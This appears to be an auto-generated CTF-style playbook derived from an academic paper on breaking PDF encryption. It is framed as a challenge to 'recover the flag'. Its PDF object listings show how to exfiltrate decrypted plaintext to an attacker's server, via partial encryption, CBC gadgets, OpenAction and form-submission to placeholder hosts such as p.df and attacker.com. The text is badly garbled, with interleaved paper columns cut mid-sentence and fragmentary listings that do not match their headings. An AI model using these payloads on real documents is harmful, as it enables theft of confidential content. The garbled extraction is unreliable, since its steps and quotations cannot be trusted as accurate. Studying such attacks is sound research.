# Practical Decryption exFiltration: Breaking PDF Encryption

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CE2F5120BFD962E0`
> Repository: url/pdf-insecurity-org-d943244fbc
> Original path: https://pdf-insecurity.org/download/paper-pdf_encryption-ccs2019.pdf
> Source: https://pdf-insecurity.org/download/paper-pdf_encryption-ccs2019.pdf
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `aes`
**Platform:** Paper Pdf Encryption Ccs 2019.pdf
**Difficulty:** 

## Description

Home/Trusted Environment The Portable Document Format, better known as PDF, is one of the Decrypted Document

## Concept

ment Services (RMS) or ePub with Digitial Rights Management (DRM) (which relies on XML Encryption), and email encryption • Security and privacy → Cryptanalysis and other attacks ; with S/MIME or OpenPGP. Many of those formats are known to Management and querying of encrypted data ; Block and stream be vulnerable to different attacks by targeting the confidentiality ciphers; Digital rights management. and integrity of the information therein [17, 25]. In 2018, the vul-

## Objective

Reproduce the documented solution for Practical Decryption exFiltration: Breaking PDF Encryption and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 5 0 obj
- 4 byte
- PDF ENCRYPTION: SECURITY ANALYSIS
- CBC Malleability

## Tools

strings, file, john

## Phases

### analysis: 5 0 obj

in Figure 2. in Figure 3. The user access permissions are stored unencrypted in The bottom of a PDF file contains two Xref Table and Trailer. the P value, which is an integer value representing a bit field of flags. special parts. The Xref Table holds a list of all objects used in the Such permissions define if printing, modifying, or copying content document and their byte offsets. It allows random access to objects is allowed. Additionally, the Perms value stores an encrypted copy without havi

**Expected:** stream
endstream
...
%%% STREAM example %%%
...
>
% stream length
...
stream
% start of the stream

### analysis: 4 byte

Victim. The victim is an individual who opens a confidential and /EncryptMetadata false Features used for encrypted PDF file. They possess the necessary keys or know the /StdCF > partially encrypted PDFs correct password and willingly follow the process of decrypting the /StrF / Identity /StmF /StdCF /EFF /StdCF document once the viewer application prompts for the password. Use StdCF to encrypt Strings are Use StdCF to encrypt all streams Attacker Capabilities. We assume that the attacker gained

**Expected:** 2 0 obj
...
>]
% Identity filter
...
/Length 40
>>
...
stream
...
BT (This unencrypted text is added!) ET
% unencrypted stream
...
endstream

### analysis: PDF ENCRYPTION: SECURITY ANALYSIS

8 In this section, we analyze the security of the PDF encryption Listing 2: Content added to an otherwise encrypted document. standard. We introduce conceptual shortcomings and cryptographic weakness in the specification which allow an attacker to inject malicious content into an otherwise encrypted document, as well The Identity filter can be applied to single streams , as shown in as interactive features which can be used to exfiltrate the plaintext. Listing 2, or to all or by setting it as th

**Expected:** endobj

### analysis: CBC Malleability

However, every gadget constructed from the 12 bytes of known plaintext from the entry leads to 20 random bytes: 4 bytes of Perms CBC gadgets. While partial encryption works on unmodified random from the Perms value itself and 16 bytes due to the unpre- ciphertext and adds additional unencrypted strings or streams, CBC dictable outcome of the decryption of the next block of ciphertext. gadgets are based on the malleability property of the CBC mode. Fortunately, most of the time, these random byte

**Expected:** stream
...
BT
%
20 random bytes
...
(This ) Tj%
20 random bytes
...
(text ) Tj%
20 random bytes
...
(is in) Tj%
20 random bytes
...
(jecte) Tj%
20 random bytes
...
(d!)
Tj%
20 random bytes
...
ET
%
20 random bytes
...
endstream

### analysis: 5 0 obj EmbeddedFile

Encrypted opened and decrypted, an OpenAction can be applied. Note that the [encrypted stream] object which contains the URL ( ) for form submission

**Expected:** http://p.df

### analysis: 7 0 obj Action

direct exfiltration of a plaintext. The PDF standard allows setting [created by attacker] a “base” URI in the Catalog object used to resolve all relative URIs {URI/SubmitForm/JS} in the document. This enables an attacker to define the encrypted xref trailer 1 /Root 1 0 R 2 /Encrypt 6 0 R 3 4 5 Figure 5: A PDF file modified by the attacker. Once the file is 6 opened, the victim enters the correct password as usual, but 7 8 due to the modification, the decrypted stream of objects 4 9 and 5 is auto

**Expected:** 1 0 obj
...
>] >>
% value set to 2 0 obj
...
/OpenAction >
% attacker’s URI
...
>>
...
endobj
...
2 0 obj
...
>]
% encryption with StdCF
...
/Length 32
...
>>
stream
...
[encrypted data]
% content to exfiltrate
...
endstream
...
endobj

### analysis: AES256

self-submitting forms the encrypted stream is referenced as a value to be submitted and therefore exfiltrated after the decryption. encrypted while strings are defined as unencrypted by setting the Identity filter. Thus, the attacker can freely modify strings in the doc- 1 ument and add additional objects containing unencrypted strings. 2 3 The content to be exfiltrated is left encrypted, see Contents and Em- 4 5 beddedFile . The most relevant object for the attack is the definition of an Action

Documented artifact:
POST / HTTP/1.1
User-Agent: AcroForms

**Expected:** Content-Length: 23
...
x=
Confidential%20content!
...
1 0 obj
...
>
...
/Names > >>] >> >>
...
>>
...
endobj
...
2 0 obj
>]
% encryption with StdCF
...
/Length 32
>>
...
1 0 obj
...
stream
...
>
% base URI set to 3 0 obj
...
endstream
...
/OpenAction >
% called URI = base(3 0) + content(4 0)
...
endobj
>>
...
endobj
...
2 0 obj
...
>]
% Identity filter
...
>>
...
stream
...
3 0 (
http://p.df/
)
% attacker’s URI (unencrypted)
endstream
...
endobj
...
4 0 obj

### analysis: AES256 (command 2)

self-submitting forms the encrypted stream is referenced as a value to be submitted and therefore exfiltrated after the decryption. encrypted while strings are defined as unencrypted by setting the Identity filter. Thus, the attacker can freely modify strings in the doc- 1 ument and add additional objects containing unencrypted strings. 2 3 The content to be exfiltrated is left encrypted, see Contents and Em- 4 5 beddedFile . The most relevant object for the attack is the definition of an Action

Documented artifact:
GET /
Confidential%20content!
HTTP/1.1

**Expected:** Content-Length: 23
...
x=
Confidential%20content!
...
1 0 obj
...
>
...
/Names > >>] >> >>
...
>>
...
endobj
...
2 0 obj
>]
% encryption with StdCF
...
/Length 32
>>
...
1 0 obj
...
stream
...
>
% base URI set to 3 0 obj
...
endstream
...
/OpenAction >
% called URI = base(3 0) + content(4 0)
...
endobj
>>
...
endobj
...
2 0 obj
...
>]
% Identity filter
...
>>
...
stream
...
3 0 (
http://p.df/
)
% attacker’s URI (unencrypted)
endstream
...
endobj
...
4 0 obj

### analysis: 1 and

18 19 A 2, such as the flexibility of an actual programming language. It (a) Modified PDF document sent to the victim (excerpt). The attacker must, however, be noted that – while JavaScript actions are part builds a URI containing the decrypted content, which is invoked of the PDF specification – various PDF applications have limited automatically once the PDF file is opened. JavaScript support or disable it by default (e.g., Perfect PDF Reader). 1

Documented artifact:
GET /
Confidential%20content!
HTTP/1.1

**Expected:** % content to exfiltrate
...
endobj

### exploitation: CBC Gadgets (Attack B)

(b) HTTP request with plaintext sent to the attacker’s web server. Not all PDF viewers support partially encrypted documents, which Figure 7: Example of direct exfiltration through hyperlinks. makes them immune to direct exfiltration attacks. However, because PDF encryption generally defines no authenticated encryption, attackers may use CBC gadgets to exfiltrate plaintext. The basic In the given example, we define the base URI within an Object idea is to modify the plaintext data directly withi

### analysis: AESV3

– the most recent encryption algorithm – this plain- text is always given by the Perms entry. For older versions, • The attack is not silent. While forms are usually submitted known plaintext from the object to be exfiltrated is necessary. in the background (by the PDF viewer itself), to open hyper- (2) Exfiltration channel : One of the interactive features described links, most applications launch an external web browser. in section 4.3 must exist. • Compared to HTTP POST, the length of HTTP GE

Documented artifact:
POST /[random bytes] HTTP/1.1

**Expected:** getDataObjectContents
...
getAnnots
...
1 0 obj
1 0 obj
...
>] >>
...
/OpenAction >
% URI set to 2 0 obj
/OpenAction 
>>
>>
...
>>
...
endobj
endobj
...
http://p.df/[4 bytes random]
...
2 0 obj
2 0 obj

% CBC gadget to prepend attacker’s URI to content
...
[encrypted data]
% content to exfiltrate
...
endobj
endobj
...
2 0 obj
...
Content-Length: 23
(
http://p.df/
[
20 bytes random
]
Confidential content!
)
...
endobj
...
x=
Confidential%20content!

### analysis: 2) apply. Additionally, the constructed URL contains ran-

However, we identified two techniques to solve this. On the one dom bytes from the gadgeting process, which may prevent the hand, we can take the last block of an unknown ciphertext and exfiltration in some cases. append it to our constructed URL, essentially reusing the correct PKCS#5 padding of the unknown plaintext. Unfortunately, this While CBC 5.2.4 Exfiltration via Half-Open Object Streams (B3). would introduce 20 bytes of random data from the gadgeting process gadgets are generally restri

**Expected:** 1 0 obj
...
>] >>
% value set to 2 0 obj
...
/OpenAction [3 0 R 4 0 R . . . 259 0 R]
% calling all 256 URIs
...
>>
...
endobj
...
2 0 obj
[encrypted data]
% content to exfiltrate
...
endobj
...
3 0 obj
...

>>
% guessing last byte
...
endobj
...
4 0 obj
...

>>
% guessing last byte
endobj
...
2 0 obj
...
. . .
>
% FlateDecode: compressed content
...
259 0 obj
...
stream
...

...
>
% guessing last byte
%[20 bytes random][20 bytes random]
...
endobj
...
(http://attacker.com)
% created using backreferences
endstream
...
endobj

## Source

- Repository: `url/pdf-insecurity-org-d943244fbc`
- Path: `https://pdf-insecurity.org/download/paper-pdf_encryption-ccs2019.pdf`
- Commit: ``
- URL: https://pdf-insecurity.org/download/paper-pdf_encryption-ccs2019.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
